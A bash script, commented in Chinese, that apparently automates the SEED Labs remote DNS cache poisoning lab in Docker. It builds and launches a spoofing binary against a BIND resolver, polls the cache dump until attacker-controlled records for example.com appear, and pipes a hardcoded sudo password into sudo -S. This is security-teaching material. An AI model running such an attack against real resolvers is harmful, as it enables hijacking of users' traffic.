#!/bin/bash
D="sudo -S"
c() { printf 'dees\n' | $D docker exec "$@" 2>&1; }
d() { printf 'dees\n' | $D docker exec -d "$@" 2>&1; }

echo "=== 0. 同步最新代码到两个 volumes"
cp /home/seed/lab13/code/attack.c /home/seed/lab13/remote/volumes/attack.c
cp /home/seed/lab13/code/attack.c /home/seed/lab13/remote/volumes/attack.c
ls -l /home/seed/lab13/remote/volumes/attack.c

echo "=== 1. 停本地实验，起远程实验"
cd /home/seed/lab13/local && printf 'dees\n' | $D docker-compose down > /tmp/switch.log 2>&1
cd /home/seed/lab13/remote && printf 'dees\n' | $D docker-compose up -d >> /tmp/switch.log 2>&1
sleep 8
c ps --format '{{.Names}}  {{.Status}}' 2>&1 || printf 'dees\n' | $D docker ps --format '{{.Names}}  {{.Status}}' 2>&1

echo "=== 2. 暖缓存（让 example.com 的委派进缓存）"
c user-10.9.0.5 dig www.example.com +short

echo "=== 3. 生成模板并编译"
cd /home/seed/lab13/remote/volumes || exit 1
python3 gen_dns_request.py > /tmp/gen.log 2>&1
python3 gen_dns_response.py >> /tmp/gen.log 2>&1
gcc -O2 -o attack attack.c 2>> /tmp/gen.log
echo "gen/build exit=$?"
ls -l ip_req.bin ip_resp.bin attack
tail -3 /tmp/gen.log

echo "=== 4. 启动攻击（后台，工作目录 /volumes）"
c seed-attacker pkill -f /volumes/attack
printf 'dees\n' | $D docker exec -d -w /volumes seed-attacker ./attack
sleep 3
c seed-attacker pgrep -af attack

echo "=== 5. 每 3 秒查一次缓存，最多 30 次"
HIT=0
for i in $(seq 1 30); do
  sleep 3
  c local-dns-server-10.9.0.53 rndc dumpdb -cache >/dev/null 2>&1
  if c local-dns-server-10.9.0.53 grep -q "attacker" /var/cache/bind/dump.db; then
    echo "*** 第 $i 次（$((i*3)) 秒）命中 ***"
    HIT=1
    break
  fi
done
echo "HIT=$HIT"

echo "=== 6. 缓存里的证据"
c local-dns-server-10.9.0.53 grep -n "attacker" /var/cache/bind/dump.db | head -5

echo "=== 7. 停攻击，验证结果"
c seed-attacker pkill -f /volumes/attack
sleep 1
echo "--- dig www.example.com（本地 DNS）"
c user-10.9.0.5 dig www.example.com +short
echo "--- dig @ns.attacker32.com www.example.com（直接问攻击者）"
c user-10.9.0.5 dig @ns.attacker32.com www.example.com +short
echo "=== DONE"
